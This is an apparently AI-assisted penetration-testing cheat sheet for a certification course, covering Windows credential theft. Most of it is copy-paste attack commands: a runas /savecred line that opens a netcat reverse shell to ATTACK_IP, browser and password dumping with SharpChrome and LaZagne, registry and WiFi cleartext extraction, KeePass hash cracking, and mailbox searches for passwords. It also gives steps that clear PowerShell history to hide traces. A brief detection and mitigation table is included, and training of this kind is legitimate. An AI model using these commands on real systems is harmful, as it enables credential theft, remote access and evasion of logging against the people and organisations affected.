

# 🛡️ Further Credential Theft: Actionable Cheat Sheet

`
tags:
  - cpts
  - penetration-testing
  - credential-hunting
  - windows
  - privilege-escalation
date: "2026-09-19"
status: complete
difficulty: intermediate

# Further Credential Theft

> **🎯 Objective:** Exploit convenience features, third-party applications, and registry misconfigurations to extract stored credentials for lateral movement or privilege escalation.

---

## 📋 Overview

Users and administrators frequently prioritize convenience over security, allowing Windows and third-party tools to save passwords. This lecture covers how to abuse saved RDP credentials, decrypt browser and password manager databases, dump credentials using automated tools, and extract cleartext secrets directly from the Windows Registry and WiFi profiles.

**Key Hunting Vectors:**
1. Windows `cmdkey` Saved Credentials
2. Browser Credentials (Chrome/Edge via SharpChrome)
3. Password Managers (KeePass `.kdbx` offline cracking)
4. Automated Credential Dumpers (LaZagne, SessionGopher)
5. Registry Cleartext (AutoLogon, PuTTY Proxy)
6. Wireless Network Profiles (WiFi passwords)

---

## 🔍 Phase 1: Discovery & Enumeration

### 1. Check Saved Windows Credentials (Cmdkey)
```cmd
# List all cached credentials on the system
cmdkey /list
```
> [!SUCCESS] Look for: `Target: LegacyGeneric:target=TERMSRV/<HOSTNAME>` with a populated `User:` field.

### 2. Check for AutoLogon in Registry
```cmd
# Query the Winlogon registry key for cleartext credentials
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
```
> [!SUCCESS] Look for: `AutoAdminLogon` = "1", `DefaultUserName`, and `DefaultPassword`.

### 3. Check for Saved WiFi Profiles
```cmd
# List all saved wireless networks
netsh wlan show profile

# Extract the cleartext password (Key Content) for a specific network
netsh wlan show profile "NETWORK_NAME" key=clear
```

### 4. Automated Credential Hunting Tools
```powershell
# LaZagne: Run all modules to dump passwords from browsers, sysadmin tools, WiFi, etc.
.\lazagne.exe all

# SessionGopher: Search registry for saved PuTTY, WinSCP, FileZilla, and RDP sessions
Import-Module .\SessionGopher.ps1
Invoke-SessionGopher -Target $env:COMPUTERNAME
```

---

## 💥 Phase 2: Exploitation

### Attack Vector 1: Abusing Cmdkey Saved Credentials
*If `cmdkey /list` shows a saved credential for another user or host.*
```cmd
# Execute a command (e.g., reverse shell, or opening a shell) as the saved user
# The /savecred flag tells Windows to use the cached password automatically
runas /savecred /user:inlanefreight\bob "C:\Windows\System32\cmd.exe /c C:\temp\nc.exe ATTACK_IP 4444 -e cmd.exe"
```

### Attack Vector 2: Extracting Browser Credentials
*Using SharpChrome to decrypt saved logins for the current user.*
```powershell
# Dump Chrome saved logins and cookies (decrypts using local DPAPI/AES keys)
.\SharpChrome.exe logins /unprotect
```
> [!WARNING] This action generates Event ID 4688 (Process Creation) and 16385 (DPAPI activity), which can trigger EDR/Blue Team alerts.

### Attack Vector 3: Cracking KeePass Databases Offline
*If you find a `.kdbx` file on the system or a network share.*
```bash
# 1. Transfer the .kdbx file to your attack machine

# 2. Extract the hash in Hashcat format (using Python 2.7 or updated keepass2john)
python2.7 keepass2john.py ILFREIGHT_Help_Desk.kdbx > keepass_hash.txt

# 3. Crack the hash offline using Hashcat (Mode 13400 for KeePass)
hashcat -m 13400 keepass_hash.txt /usr/share/wordlists/rockyou.txt
```

### Attack Vector 4: Extracting PuTTY Proxy Credentials
*If SessionGopher or manual registry checks reveal saved PuTTY sessions.*
```powershell
# 1. List saved PuTTY sessions
reg query HKEY_CURRENT_USER\SOFTWARE\SimonTatham\PuTTY\Sessions

# 2. Query a specific session for cleartext proxy credentials
reg query "HKEY_CURRENT_USER\SOFTWARE\SimonTatham\PuTTY\Sessions\kali%20ssh"
```
> [!SUCCESS] Look for `ProxyUsername` and `ProxyPassword` values.

### Attack Vector 5: Email Harvesting
*If you have access to a domain user's Outlook/Exchange mailbox.*
```powershell
# Use MailSniper to search the mailbox for sensitive keywords
# (Requires appropriate mailbox access and MailSniper loaded)
Invoke-MailSearch -Mailbox target.user@domain.local -SearchTerms "password","creds","initial"
```

---

## 🧠 Phase 3: Post-Exploitation & Cleanup

Credential theft tools are **highly noisy**. Proper cleanup and operational security are critical.

### Cleanup & Operational Security
```powershell
# 1. Delete downloaded tools (LaZagne, SessionGopher, SharpChrome)
Remove-Item -Path .\lazagne.exe, .\SessionGopher.ps1, .\SharpChrome.exe -Force

# 2. Clear PowerShell history to remove traces of tool execution
Remove-Item (Get-PSReadLineOption).HistorySavePath -ErrorAction SilentlyContinue

# 3. If you used runas /savecred, be aware the credential remains cached. 
#    (Do NOT delete it unless required by engagement rules, as it may break user workflows).
```

---

## 🗺️ Exam Mental Model

```text
Further Credential Theft
 ├── Cmdkey             ➔ cmdkey /list ➔ runas /savecred /user:TARGET "cmd"
 ├── Browser            ➔ SharpChrome.exe logins /unprotect
 ├── KeePass            ➔ Download .kdbx ➔ keepass2john ➔ hashcat -m 13400
 ├── Registry Secrets   ➔ reg query ...\Winlogon (AutoLogon) OR ...\PuTTY\Sessions (Proxy)
 ├── WiFi               ➔ netsh wlan show profile "Name" key=clear
 └── Shotgun Tools      ➔ lazagne.exe all OR Invoke-SessionGopher
```

---

## 🛡️ Defensive Perspective

| Attack Vector | Detection (Windows Event Logs) | Mitigation |
|---|---|---|
| Cmdkey Abuse | Event ID 4648 (Logon using explicit credentials) | Disable "Save Credentials" via Group Policy; monitor for unusual `runas` execution. |
| Browser Dumping | Event ID 4688 (SharpChrome execution), 16385 (DPAPI access) | Restrict execution of unauthorized binaries; monitor DPAPI master key access. |
| Registry AutoLogon | Event ID 4657 (Registry value modified) | Use Sysinternals `Autologon.exe` (encrypts as LSA secret) instead of cleartext registry keys. |
| KeePass Exfiltration | Event ID 4663 (File access on `.kdbx`), 4688 (keepass2john execution) | Enforce strong master passwords; monitor for large file transfers of `.kdbx` extensions. |
| WiFi Dumping | Event ID 4688 (`netsh wlan` execution) | Restrict `netsh` execution for standard users; use 802.1X authentication instead of PSK. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **`runas /savecred` is a golden ticket**: If `cmdkey` shows a saved credential, you can execute *any* command as that user without knowing the password.
> 2. **KeePass is cracked offline**: Never try to crack a `.kdbx` file on the target machine. Download it and use `keepass2john` + `hashcat -m 13400` on your attack box.
> 3. **Registry is not always secure**: AutoLogon and PuTTY Proxy settings are notorious for storing cleartext passwords in the registry, accessible to standard users or via `HKEY_USERS` enumeration.
> 4. **Automated tools are noisy**: LaZagne and SharpChrome are highly effective but generate significant telemetry. Use them strategically, not blindly.

---

## 🔗 Related Topics
- [[Windows DPAPI Internals]]
- [[Lateral Movement Techniques]]
- [[Hashcat Cheat Sheet]]
- [[Windows Registry Enumeration]]

---

## 🧪 Practice
- [ ] Spawn a Windows HTB machine and run `cmdkey /list`. If a credential exists, practice using `runas /savecred` to spawn a reverse shell.
- [ ] Find a `.kdbx` file on an HTB machine, transfer it to your attack box, and successfully crack it using `keepass2john` and `hashcat`.
- [ ] Manually query the `Winlogon` registry key to check for AutoLogon credentials.
- [ ] Run `lazagne.exe all` and analyze the output to understand what applications it successfully extracted passwords from.
```

### Why this structure works for you:
1. **Conceptual Clarity First**: The plain-English breakdown explains *why* these vulnerabilities exist (convenience over security) before showing you the commands.
2. **HTB-Ready Commands**: Every exploit vector has a direct, copy-pasteable command block with clear success indicators (`[!SUCCESS]`).
3. **Offline Cracking Emphasis**: Highlights the critical HTB workflow for KeePass (download ➔ `keepass2john` ➔ `hashcat`), which is a very common exam scenario.
4. **Noise Awareness**: The defensive perspective and takeaways explicitly warn you about the telemetry generated by tools like SharpChrome and LaZagne, helping you make better tactical decisions during an assessment.